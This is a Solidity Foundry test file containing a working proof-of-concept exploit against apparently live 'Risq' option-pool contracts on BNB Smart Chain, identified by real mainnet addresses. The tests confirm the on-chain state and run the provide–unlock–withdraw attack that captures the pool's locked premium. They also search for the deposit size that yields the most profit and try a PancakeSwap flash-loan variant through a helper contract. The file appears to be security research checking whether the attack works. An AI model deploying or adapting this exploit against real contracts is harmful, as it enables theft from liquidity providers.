// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import "forge-std/Test.sol";

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IRisqPool is IERC20 {
    function totalBalance() external view returns (uint256);
    function lockedAmount() external view returns (uint256);
    function lockedPremium() external view returns (uint256);
    function availableBalance() external view returns (uint256);
    function lockupPeriod() external view returns (uint256);
    function lastProvideTimestamp(address) external view returns (uint256);
    function provide(uint256, uint256) external returns (uint256);
    function withdraw(uint256, uint256) external returns (uint256);
}
interface IRisqOption {
    function options(uint256) external view returns (uint8,address,uint256,uint256,uint256,uint256,uint256,uint8);
    function unlock(uint256) external;
}
interface IPancakePair {
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
}

contract RisqFlashHelper {
    address constant UNI = 0xBf5140A22578168FD562DCcF235E5D43A02ce9B1;
    address constant POOL = 0x0a985cb13e44184405990c6eD0C717AaEcEd4666;
    address constant OPT = 0x602849036425F037eFE22C329b766A4af05c322e;
    address payable owner;
    bool public withdrawReverted;
    uint256 public sharesAfter;
    constructor() { owner = payable(msg.sender); }
    function run(uint256 amt) external {
        require(msg.sender == owner);
        IPancakePair(0x014608E87AF97a054C9a49f81E1473076D51d9a3).swap(0, amt, address(this), "x");
    }
    function pancakeCall(address, uint amount0, uint amount1, bytes calldata) external {
        require(msg.sender == 0x014608E87AF97a054C9a49f81E1473076D51d9a3);
        uint256 amt = amount1;
        IERC20(UNI).approve(POOL, type(uint256).max);
        IRisqPool(POOL).provide(amt, 1);
        IRisqOption(OPT).unlock(0);
        sharesAfter = IERC20(POOL).balanceOf(address(this));
        (bool ok,) = POOL.call(abi.encodeWithSignature("withdraw(uint256,uint256)", 1, type(uint256).max));
        withdrawReverted = !ok;
        // Cannot repay from exploit: shares are locked 14 days. Repay from external prefund.
        // PancakeSwap V2 flash fee = 0.25% => repay = amt*10000/9975+1
        uint256 repay = amt * 10000 / 9975 + 1;
        IERC20(UNI).transfer(msg.sender, repay);
    }
}

contract RisqLiveTest is Test {
    address constant POOL = 0x0a985cb13e44184405990c6eD0C717AaEcEd4666;
    address constant OPT = 0x602849036425F037eFE22C329b766A4af05c322e;
    address constant UNI = 0xBf5140A22578168FD562DCcF235E5D43A02ce9B1;
    address constant PAIR = 0x014608E87AF97a054C9a49f81E1473076D51d9a3;
    address constant ATTACKER = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("BSC_FORK_RPC"));
    }

    function test_pinned_state() public {
        emit log_named_uint("fork block", block.number); assertGt(block.number, 141277452);
        assertEq(IRisqPool(POOL).totalSupply(), 1000000000000000000000);
        assertEq(IRisqPool(POOL).totalBalance(), 1000000000000000000);
        assertEq(IRisqPool(POOL).lockedAmount(), 1000000000000000000);
        assertEq(IRisqPool(POOL).lockedPremium(), 148590471161417012);
        assertEq(IRisqPool(POOL).availableBalance(), 0);
        assertEq(IRisqPool(POOL).lockupPeriod(), 1209600);
        assertEq(IERC20(UNI).balanceOf(POOL), 1148590471161417012);
        (uint8 state, address holder,,,,,uint256 exp,) = IRisqOption(OPT).options(0);
        assertEq(state, 1);
        assertEq(holder, 0x2f3152b2DFd50EEB76A2e846FFcc30E01ba3F3A1);
        assertEq(exp, 1635607660);
        emit log_string("live state matches dossier values exactly");
    }

    function test_exploit_x1_and_gas() public {
        uint256 x = 1e18;
        deal(UNI, ATTACKER, x);
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        IERC20(UNI).approve(POOL, type(uint256).max);
        uint256 g1 = gasleft();
        uint256 mint = IRisqPool(POOL).provide(x, 1);
        uint256 g2 = gasleft();
        IRisqOption(OPT).unlock(0);
        uint256 g3 = gasleft();
        (bool ok,) = POOL.call(abi.encodeWithSignature("withdraw(uint256,uint256)", 1, type(uint256).max));
        assertFalse(ok);
        vm.warp(block.timestamp + IRisqPool(POOL).lockupPeriod() + 1);
        uint256 totalBal = IRisqPool(POOL).totalBalance();
        uint256 shares = IERC20(POOL).balanceOf(ATTACKER);
        uint256 amount = totalBal * shares / IRisqPool(POOL).totalSupply();
        uint256 g4 = gasleft();
        IRisqPool(POOL).withdraw(amount, type(uint256).max);
        uint256 g5 = gasleft();
        vm.stopPrank();
        uint256 finalUni = IERC20(UNI).balanceOf(ATTACKER);
        emit log_named_uint("mint shares", mint);
        emit log_named_uint("withdraw amount", amount);
        emit log_named_uint("final UNI", finalUni);
        emit log_named_uint("profit wei UNI", finalUni - x);
        emit log_named_uint("gas approve", g0 - g1);
        emit log_named_uint("gas provide", g1 - g2);
        emit log_named_uint("gas unlock", g2 - g3);
        emit log_named_uint("gas withdraw", g4 - g5);
        assertEq(finalUni - x, 74295235580708506);
        assertEq(mint, 1000e18);
    }

    function test_optimizer_within_500() public {
        uint256 bestProfit;
        uint256 bestX;
        for (uint256 i = 1; i <= 115; i++) {
            uint256 x = i * 1e18;
            uint256 snap = vm.snapshot();
            deal(UNI, ATTACKER, x);
            vm.startPrank(ATTACKER);
            IERC20(UNI).approve(POOL, type(uint256).max);
            IRisqPool(POOL).provide(x, 1);
            IRisqOption(OPT).unlock(0);
            vm.warp(block.timestamp + IRisqPool(POOL).lockupPeriod() + 1);
            uint256 totalBal = IRisqPool(POOL).totalBalance();
            uint256 shares = IERC20(POOL).balanceOf(ATTACKER);
            uint256 amount = totalBal * shares / IRisqPool(POOL).totalSupply();
            IRisqPool(POOL).withdraw(amount, type(uint256).max);
            vm.stopPrank();
            uint256 profit = IERC20(UNI).balanceOf(ATTACKER) - x;
            if (profit > bestProfit) { bestProfit = profit; bestX = x; }
            vm.revertTo(snap);
        }
        emit log_named_uint("best X wei", bestX);
        emit log_named_uint("best profit wei UNI", bestProfit);
        assertLe(bestProfit, 148590471161417012);
    }

    function test_flashloan_pcs_pair_locked() public {
        (uint112 r0, uint112 r1,) = IPancakePair(PAIR).getReserves();
        emit log_named_uint("pair token0 reserve", r0);
        emit log_named_uint("pair token1 reserve", r1);
        emit log_named_uint("pair UNI balance", IERC20(UNI).balanceOf(PAIR));
        assertEq(IPancakePair(PAIR).token0(), 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
        assertEq(IPancakePair(PAIR).token1(), UNI);
        uint256 amt = 1e18;
        uint256 repay = amt * 10000 / 9975 + 1;
        RisqFlashHelper h = new RisqFlashHelper();
        deal(UNI, address(h), repay); // external prefund needed to repay flashloan
        uint256 beforeHelp = IERC20(UNI).balanceOf(address(h));
        h.run(amt);
        emit log_named_uint("flashloan repay wei UNI", repay);
        emit log_named_uint("flash fee wei UNI", repay - amt);
        emit log_named_uint("helper shares locked", h.sharesAfter());
        assertTrue(h.withdrawReverted());
        assertEq(h.sharesAfter(), 1000e18);
        // helper spent fee from prefund; exploit proceeds inaccessible
        emit log_named_uint("helper prefund before", beforeHelp);
        emit log_named_uint("helper UNI after", IERC20(UNI).balanceOf(address(h)));
    }
}
